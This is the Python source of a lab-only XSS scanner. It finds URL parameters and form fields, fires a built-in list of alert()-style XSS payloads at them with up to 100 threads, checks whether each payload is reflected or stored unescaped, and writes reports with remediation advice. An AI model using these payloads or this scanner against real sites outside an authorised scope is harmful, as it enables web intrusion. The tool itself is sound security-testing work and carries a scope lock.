#!/usr/bin/env python3
"""
lab-xss-tester -- MAX aggressive reflected / stored XSS tester for the LAB ONLY.

Lab proof only. Harmless test strings only (e.g. <script>alert('LAB')</script>).
Never run against a real site. The hard scope lock below refuses any URL that
is not a lab host (localhost / 127.0.0.1 / 172.20.0.0/16, or the scope file).

Usage:
    python3 xss_tester.py --url http://localhost:5000/search?q=LABTEST
    python3 xss_tester.py --url http://localhost:5000/search?q=LABTEST --safe
    python3 xss_tester.py --url http://localhost:5000/search?q=LABTEST --max --threads 50
    python3 xss_tester.py --url http://localhost:5000/search?q=LABTEST --dry-run

Modes:
    MAX  (default) : all payloads, 100 threads, zero delay.
    --safe         : first 10 payloads only, 10 threads, 0.2s delay.
    --dry-run      : print the plan, load payloads, scope-check, send NO requests.

Findings are saved as report.md + findings.json in the evidence directory.
"""

import argparse
import html
import ipaddress
import json
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

# ---------------------------------------------------------------------------
# Hard scope lock -- import the shared gate, fall back to an inline check.
# ---------------------------------------------------------------------------
TOOL_NAME = "lab-xss-tester"
MARKER = "LABXSS123"  # unique token inside some payloads; proves reflection

TOOLS_DIR = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(TOOLS_DIR))

try:
    from common.scope import auto_threads, check_url_or_exit, evidence_dir
    HAVE_SCOPE = True
except Exception:  # scope.py is built by another agent; inline fallback
    HAVE_SCOPE = False

    def check_url_or_exit(url, scope_file=None):
        """Fallback scope gate: ONLY localhost / 127.0.0.1 / 172.20.0.0/16."""
        host = (urlparse(url).hostname or "").lower()
        allowed = host in ("localhost", "127.0.0.1", "::1")
        if not allowed:
            try:
                allowed = ipaddress.ip_address(host) in ipaddress.ip_network(
                    "172.20.0.0/16"
                )
            except ValueError:
                allowed = False
        if not allowed:
            print(f"OUT OF SCOPE — LAB ONLY: {url}", file=sys.stderr)
            print("Refusing to test a non-lab host. Use a localhost lab URL.",
                  file=sys.stderr)
            sys.exit(1)

    def evidence_dir(tool_name):
        """Fallback evidence dir: <lab-tools>/evidence/<tool>/<timestamp>/"""
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
        path = Path(__file__).resolve().parents[2] / "evidence" / tool_name / stamp
        path.mkdir(parents=True, exist_ok=True)
        return path

    def auto_threads():
        """Fallback thread tuner (same contract as the real scope.py):
        10 in safe mode, 20 in MAX when RAM is under 8 GB, else 100."""
        if "--safe" in sys.argv:
            return 10
        try:
            mem_kb = 0
            for line in Path("/proc/meminfo").read_text().splitlines():
                if line.startswith("MemTotal"):
                    mem_kb = int(line.split()[1])
                    break
            if mem_kb / 1024 / 1024 < 8:
                return 20
        except Exception:
            pass
        return 100


# ---------------------------------------------------------------------------
# Visual layer (tools/common/fx.py): banner, spinner, progress bar.
# Falls back to plain-text versions if fx.py is missing, so the tool still
# works exactly as before (only the colors/animations go).
# ---------------------------------------------------------------------------
try:
    from common import fx
    HAVE_FX = True
except Exception:  # fx.py missing -- plain fallback
    HAVE_FX = False

    class _FxBar:
        """No-op ProgressBar / Spinner when fx.py is missing."""

        def __init__(self, *args, **kwargs):
            self.label = kwargs.get("label") or (
                args[0] if args and isinstance(args[0], str) else "working")

        def update(self, *args, **kwargs):
            return None

        def finish(self, final=None):
            if final:
                print(final)

        def start(self):
            print(f"  [{self.label}] running...")
            return self

        def stop(self, final=None):
            if final:
                print(final)

        def __enter__(self):
            return self.start()

        def __exit__(self, *exc):
            return False

    class _NoFx:
        """Plain-text fx when tools/common/fx.py is missing."""

        def __getattr__(self, name):
            if name == "paint":
                return lambda text, _color: text
            if name in ("ProgressBar", "Spinner"):
                return _FxBar
            if name in ("ok", "hit", "warn", "info", "fail"):
                tags = {"ok": "+", "hit": "!", "warn": "~",
                        "info": "*", "fail": "x"}
                return lambda text: print(f"[{tags[name]}] {text}")
            if name == "hit_flash":
                return lambda text: print(f">>> {text} <<<")
            if name == "section":
                return lambda title, subtitle=None: print(f"// {title}")
            if name == "verdict_box":
                return lambda verdict: print(f"VERDICT: {verdict}")
            if name == "banner":
                def _banner(title, subtitle=None, skull=False):
                    print(title)
                    if subtitle:
                        print(subtitle)
                return _banner
            return lambda *args, **kwargs: None

    fx = _NoFx()


# ---------------------------------------------------------------------------
# HTTP layer: requests if available, urllib fallback. No pip installs.
# ---------------------------------------------------------------------------
try:
    import requests

    HAVE_REQUESTS = True
except ImportError:
    HAVE_REQUESTS = False
    import urllib.error
    import urllib.request


def http_request(method, url, data=None, timeout=10):
    """One HTTP request. Returns (status_code, body_text, elapsed_seconds).

    On connection error returns (0, "", elapsed) so one dead target never
    crashes the whole run.
    """
    # GET requests carry parameters in the URL query string, not the body
    # (this matters for GET forms -- otherwise the server never sees them).
    if method.upper() == "GET" and data:
        sep = "&" if "?" in url else "?"
        url = url + sep + urlencode(data)
        data = None
    start = time.monotonic()
    try:
        if HAVE_REQUESTS:
            resp = requests.request(method, url, data=data, timeout=timeout)
            return resp.status_code, resp.text, time.monotonic() - start
        # urllib fallback
        body = urlencode(data).encode() if data is not None else None
        req = urllib.request.Request(url, data=body, method=method)
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), (
                time.monotonic() - start
            )
    except Exception as exc:  # connection refused, timeout, DNS, ...
        return 0, f"REQUEST FAILED: {exc}", time.monotonic() - start


# ---------------------------------------------------------------------------
# Payloads: file first, built-in fallback (tool still runs without the file).
# ---------------------------------------------------------------------------
BUILTIN_PAYLOADS = [
    "<script>alert('LABXSS123')</script>",
    "<script>alert('LAB')</script>",
    "<img src=x onerror=alert('LAB')>",
    "<svg onload=alert('LAB')>",
    "\"><script>alert('LAB')</script>",
    "'><img src=x onerror=alert('LAB')>",
    "<body onload=alert('LAB')>",
    "<iframe src=javascript:alert('LAB')>",
    "<details open ontoggle=alert('LAB')>",
    "<a href=javascript:alert('LAB')>click</a>",
    "\" onmouseover=alert('LAB')",
    "<input onfocus=alert('LAB') autofocus>",
    "<math><mi//xlink:href=\"data:x,<script>alert('LAB')</script>\">",
    "<<script>alert('LAB');//<</script>",
    "<script>alert(String.fromCharCode(76,65,66))</script>",
    "<img src=x onerror=alert('LABXSS123')>",
]


def load_payloads(max_mode):
    """Load payloads/xss.txt if present, else the built-in list.

    MAX  -> all payloads.  Safe -> first 10 only.
    Returns (payloads, source_description).
    """
    tool_dir = Path(__file__).resolve().parent
    candidates = [
        tool_dir.parent.parent.parent / "payloads" / "xss.txt",
        Path.cwd() / "payloads" / "xss.txt",
    ]
    for path in candidates:
        try:
            if path.is_file():
                lines = [
                    line.strip()
                    for line in path.read_text(encoding="utf-8").splitlines()
                ]
                payloads = [line for line in lines if line and not line.startswith("#")]
                if payloads:
                    # De-duplicate (the file repeats some payloads); keep order.
                    seen, unique = set(), []
                    for p in payloads:
                        if p not in seen:
                            seen.add(p)
                            unique.append(p)
                    total_lines = len(payloads)
                    payloads = unique
                    if not max_mode:
                        payloads = payloads[:10]
                    return payloads, (
                        f"file: {path} ({len(payloads)} unique of "
                        f"{total_lines} lines loaded)"
                    )
        except Exception:
            continue
    payloads = BUILTIN_PAYLOADS if max_mode else BUILTIN_PAYLOADS[:10]
    return payloads, f"built-in fallback ({len(payloads)} payloads, file not found)"


# ---------------------------------------------------------------------------
# Form discovery: parse <form>/<input>/<textarea>/<select> with html.parser.
# ---------------------------------------------------------------------------
class FormParser(HTMLParser):
    """Collects every form on a page and its named fields. No bs4 needed."""

    # Field types we test. submit/button/reset/image/file carry no text input.
    SKIP_TYPES = {"submit", "button", "reset", "image", "file", "checkbox", "radio"}

    def __init__(self, base_url):
        super().__init__()
        self.base_url = base_url
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            action = urljoin(self.base_url, attrs.get("action", ""))
            self._current = {
                "action": action or self.base_url,
                "method": attrs.get("method", "get").lower(),
                "fields": [],  # [{"name": ..., "type": ...}]
            }
            self.forms.append(self._current)
        elif tag == "input" and self._current is not None:
            name = attrs.get("name")
            if name and attrs.get("type", "text").lower() not in self.SKIP_TYPES:
                self._current["fields"].append(
                    {"name": name, "type": attrs.get("type", "text")}
                )
        elif tag == "textarea" and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["fields"].append({"name": name, "type": "textarea"})
        elif tag == "select" and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["fields"].append({"name": name, "type": "select"})


def discover_test_points(url, fetch_page=True):
    """Build the list of test points.

    1. Every query param in --url (e.g. ?q=LABTEST -> param "q").
    2. Every named field of every <form> on the fetched page.
    Returns (points, fetch_note). A point is a dict describing how to send it.
    """
    points = []
    parsed = urlparse(url)
    base_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
    for name, _value in parse_qsl(parsed.query, keep_blank_values=True):
        points.append({"kind": "url-param", "name": name, "page": base_url or url})

    note = "page fetch skipped"
    if fetch_page:
        _status, body, _elapsed = http_request("GET", base_url or url)
        if _status == 200 and body and not body.startswith("REQUEST FAILED"):
            parser = FormParser(base_url or url)
            try:
                parser.feed(body)
            except Exception:
                pass
            for form in parser.forms:
                for field in form["fields"]:
                    points.append(
                        {
                            "kind": "form-field",
                            "name": field["name"],
                            "page": base_url or url,
                            "form": form,
                        }
                    )
            note = f"fetched {base_url or url}: {len(parser.forms)} form(s) found"
        else:
            note = f"could not fetch page ({_status}); form fields not discovered"

    # De-duplicate identical (kind, name, page) points, keep order.
    seen, unique = set(), []
    for point in points:
        key = (point["kind"], point["name"], point.get("page", ""))
        if key not in seen:
            seen.add(key)
            unique.append(point)
    return unique, note


# ---------------------------------------------------------------------------
# One test: send one payload to one test point, check for reflection.
# ---------------------------------------------------------------------------
def snippet_around(body, needle, radius=120):
    """Short context around the first match, for the evidence report."""
    idx = body.find(needle)
    if idx < 0:
        return ""
    start = max(0, idx - radius)
    end = min(len(body), idx + len(needle) + radius)
    return body[start:end].replace("\n", " ")[: 2 * radius + len(needle)]


def test_one(point, payload, delay):
    """Send payload to one test point. Returns a result dict."""
    if delay:
        time.sleep(delay)
    # Build the request for this test point.
    if point["kind"] == "url-param":
        parsed = urlparse(point["page"])
        query = dict(parse_qsl(parsed.query, keep_blank_values=True))
        # Re-attach the original URL's query, then overwrite our param.
        orig = urlparse(point.get("full_url", point["page"]))
        query = dict(parse_qsl(orig.query, keep_blank_values=True))
        query[point["name"]] = payload
        target = urlunparse(
            (orig.scheme, orig.netloc, orig.path, "", urlencode(query), "")
        )
        status, body, elapsed = http_request("GET", target)
        sent = f"GET {target}"
    else:
        form = point["form"]
        data = {field["name"]: "LABTEST" for field in form["fields"]}
        data[point["name"]] = payload
        method = "POST" if form["method"] == "post" else "GET"
        status, body, elapsed = http_request(method, form["action"], data=data)
        sent = f"{method} {form['action']}  data={data}"

    # Detection: payload (or the unique marker) reflected UNESCAPED.
    reflected = payload in body or MARKER in body
    escaped = html.escape(payload) in body and payload not in body
    needle = payload if payload in body else (MARKER if MARKER in body else "")
    result = {
        "point": f"{point['kind']}:{point['name']}",
        "page": point.get("page", ""),
        "payload": payload,
        "vulnerable": bool(reflected),
        "escaped_instead": bool(escaped and not reflected),
        "status": status,
        "response_len": len(body),
        "elapsed_s": round(elapsed, 3),
        "evidence": snippet_around(body, needle) if reflected else "",
        "sent": sent[:500],
        "stored_candidate": False,
    }

    # Stored-XSS check: re-fetch the page; payload still there = stored.
    if reflected and point["kind"] == "form-field":
        _s, body2, _e = http_request("GET", point["page"])
        if payload in body2 or MARKER in body2:
            result["stored_candidate"] = True
            result["evidence"] = snippet_around(body2, needle or payload)
    return result


# ---------------------------------------------------------------------------
# Reporting.
# ---------------------------------------------------------------------------
FIX_TEXT = (
    "Fix: escape all user input on output (context-aware encoding), "
    "set a Content-Security-Policy that blocks inline scripts, and mark "
    "cookies HttpOnly + Secure so a successful XSS cannot steal sessions."
)


def write_reports(out_dir, url, mode, threads, payload_source, points, results):
    """Write report.md + findings.json into the evidence directory."""
    out_dir = Path(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # Per-field summary: vulnerable if ANY payload reflected.
    per_field = {}
    for res in results:
        key = res["point"]
        entry = per_field.setdefault(
            key, {"point": key, "vulnerable": False, "working_payloads": [],
                  "stored": False, "tests": 0}
        )
        entry["tests"] += 1
        if res["vulnerable"]:
            entry["vulnerable"] = True
            entry["working_payloads"].append(res["payload"])
        if res["stored_candidate"]:
            entry["stored"] = True

    vuln_count = sum(1 for e in per_field.values() if e["vulnerable"])
    stored_count = sum(1 for e in per_field.values() if e["stored"])

    lines = [
        "# lab-xss-tester report",
        "",
        f"- Target: `{url}`",
        f"- Run: {now} | Mode: {mode} | Threads: {threads}",
        f"- Payloads: {payload_source}",
        f"- Test points: {len(points)} | Tests run: {len(results)}",
        f"- Vulnerable fields: {vuln_count} | Stored-XSS candidates: {stored_count}",
        "",
        "## Per-field results",
        "",
        "| Field | Vulnerable | Stored? | Working payload |",
        "|---|---|---|---|",
    ]
    for key in sorted(per_field):
        entry = per_field[key]
        payloads = "; ".join(entry["working_payloads"][:3]) if entry["working_payloads"] else "-"
        lines.append(
            f"| {entry['point']} | {'YES' if entry['vulnerable'] else 'no'} | "
            f"{'YES' if entry['stored'] else 'no'} | `{payloads}` |"
        )
    lines += [
        "",
        "## Fix",
        "",
        FIX_TEXT,
        "",
        "## Notes",
        "",
        "- Harmless lab payloads only; nothing destructive was sent.",
        "- 'Vulnerable' means the payload (or the unique marker "
        f"{MARKER}) came back unescaped in the response.",
        "- 'Stored?' means the payload was still visible on a re-fetch of the page.",
        "- A field showing 'no' was still tested against every payload; "
        "the tool never stops at the first hit.",
        "",
    ]
    (out_dir / "report.md").write_text("\n".join(lines), encoding="utf-8")

    findings = {
        "tool": TOOL_NAME,
        "target": url,
        "run": now,
        "mode": mode,
        "threads": threads,
        "payload_source": payload_source,
        "test_points": [f"{p['kind']}:{p['name']}" for p in points],
        "summary": {
            "test_points": len(points),
            "tests_run": len(results),
            "vulnerable_fields": vuln_count,
            "stored_candidates": stored_count,
        },
        "per_field": list(per_field.values()),
        "fix": FIX_TEXT,
        "results": results,
    }
    (out_dir / "findings.json").write_text(
        json.dumps(findings, indent=2), encoding="utf-8"
    )
    return per_field, vuln_count


# ---------------------------------------------------------------------------
# CLI.
# ---------------------------------------------------------------------------
def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Lab-only MAX aggressive XSS tester (reflected + stored). "
        "Harmless payloads only. Refuses non-lab URLs.",
        epilog="Example: python3 xss_tester.py --url "
        "http://localhost:5000/search?q=LABTEST",
    )
    parser.add_argument("--url", required=True,
                        help="Lab target URL, e.g. http://localhost:5000/search?q=LABTEST")
    parser.add_argument("--max", action="store_true",
                        help="MAX aggressive mode (default): all payloads, 100 threads, no delay")
    parser.add_argument("--safe", action="store_true",
                        help="Gentle mode: first 10 payloads, 10 threads, 0.2s delay")
    parser.add_argument("--dry-run", action="store_true",
                        help="Print the plan, load payloads, scope-check, send NO requests")
    parser.add_argument("--threads", type=int, default=None,
                        help="Worker threads (default 100 in MAX, 10 in safe)")
    parser.add_argument("--scope", default="scope.txt",
                        help="Scope file passed to the scope gate (default: scope.txt)")
    parser.add_argument("--no-color", action="store_true",
                        help="Plain output, no ANSI colors")
    parser.add_argument("--no-fx", action="store_true",
                        help="No animations at all, plain fast output")
    args = parser.parse_args(argv)

    # --- Scope lock FIRST, before any request (dry-run sends none anyway). ---
    check_url_or_exit(args.url, args.scope)

    fx.configure_fx(no_color=args.no_color, no_fx=args.no_fx)
    fx.banner("LAB-XSS-TESTER", "reflected + stored XSS  //  lab only")

    max_mode = not args.safe  # MAX is the default; --safe opts out.
    mode = "MAX" if max_mode else "safe"
    # Explicit --threads wins; otherwise auto_threads() tunes for this
    # machine (100 MAX, 20 MAX on <8 GB RAM, 10 safe). Safe never exceeds 10.
    threads = args.threads if args.threads is not None else auto_threads()
    if not max_mode:
        threads = min(threads, 10)
    delay = 0.0 if max_mode else 0.2

    payloads, payload_source = load_payloads(max_mode)

    # Test points known without fetching: the --url query params.
    parsed = urlparse(args.url)
    url_params = [name for name, _ in parse_qsl(parsed.query, keep_blank_values=True)]

    if args.dry_run:
        print(f"[{TOOL_NAME}] DRY RUN -- no requests will be sent (0 requests).")
        print(f"  Target : {args.url}")
        print(f"  Scope  : OK (lab host, scope file: {args.scope})")
        print(f"  Mode   : {mode} | Threads: {threads} | Delay: {delay}s")
        print(f"  Payloads: {payload_source}")
        print(f"  URL query params to test: {url_params or ['(none in URL)']}")
        print("  Form fields: discovered at run time by fetching the page "
              "(skipped in dry-run, no requests sent).")
        print(f"  Planned tests: {len(url_params)} URL param(s) x {len(payloads)} "
              f"payload(s), plus one test per form field per payload.")
        print("  Evidence: report.md + findings.json in the evidence directory.")
        return 0

    print(f"[{TOOL_NAME}] mode={mode} threads={threads} payloads={payload_source}")
    points, fetch_note = discover_test_points(args.url)
    # Keep the full URL on url-param points so the original query survives.
    for point in points:
        if point["kind"] == "url-param":
            point["full_url"] = args.url
    print(f"[{TOOL_NAME}] {fetch_note}")
    print(f"[{TOOL_NAME}] test points ({len(points)}): "
          f"{[p['kind'] + ':' + p['name'] for p in points]}")
    if not points:
        print(f"[{TOOL_NAME}] No test points found (no URL params, no forms). "
              "Nothing to test -- exiting.", file=sys.stderr)
        return 2

    # --- Run every field x every payload. Never stop at the first hit. ---
    results = []
    jobs = [(point, payload) for point in points for payload in payloads]
    bar = fx.ProgressBar(total=len(jobs), label="xss")
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = {
            pool.submit(test_one, point, payload, delay): (point, payload)
            for point, payload in jobs
        }
        for future in as_completed(futures):
            try:
                results.append(future.result())
                bar.update(len(results))
            except Exception as exc:  # one failed test must not kill the run
                point, payload = futures[future]
                results.append({
                    "point": f"{point['kind']}:{point['name']}",
                    "page": point.get("page", ""), "payload": payload,
                    "vulnerable": False, "escaped_instead": False, "status": 0,
                    "response_len": 0, "elapsed_s": 0.0,
                    "evidence": f"TEST ERROR: {exc}", "sent": "",
                    "stored_candidate": False,
                })
                bar.update(len(results))
    bar.finish()

    out_dir = evidence_dir(TOOL_NAME)
    per_field, vuln_count = write_reports(
        out_dir, args.url, mode, threads, payload_source, points, results
    )

    print(fx.paint(f"[{TOOL_NAME}] done: {len(results)} tests, "
                   f"{vuln_count} vulnerable field(s).",
                   "red" if vuln_count > 0 else "green"))
    for key in sorted(per_field):
        entry = per_field[key]
        mark = "VULNERABLE" if entry["vulnerable"] else "ok"
        stored = " (stored candidate!)" if entry["stored"] else ""
        if entry["vulnerable"]:
            fx.hit(f"  {entry['point']}: {mark}{stored}")
        else:
            fx.ok(f"  {entry['point']}: {mark}{stored}")
        for payload in entry["working_payloads"][:3]:
            print(f"    working payload: {payload}")
    print(f"[{TOOL_NAME}] evidence saved to: {out_dir}")
    print(f"[{TOOL_NAME}] fix: {FIX_TEXT}")
    if vuln_count > 0:
        fx.hit_flash(f"{vuln_count} vulnerable field(s) -- see the report")
    print(fx.paint(f"[{TOOL_NAME}] VERDICT: "
                   f"{'VULNERABLE' if vuln_count > 0 else 'NO VULN FOUND IN LAB'}",
                   "red" if vuln_count > 0 else "green"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
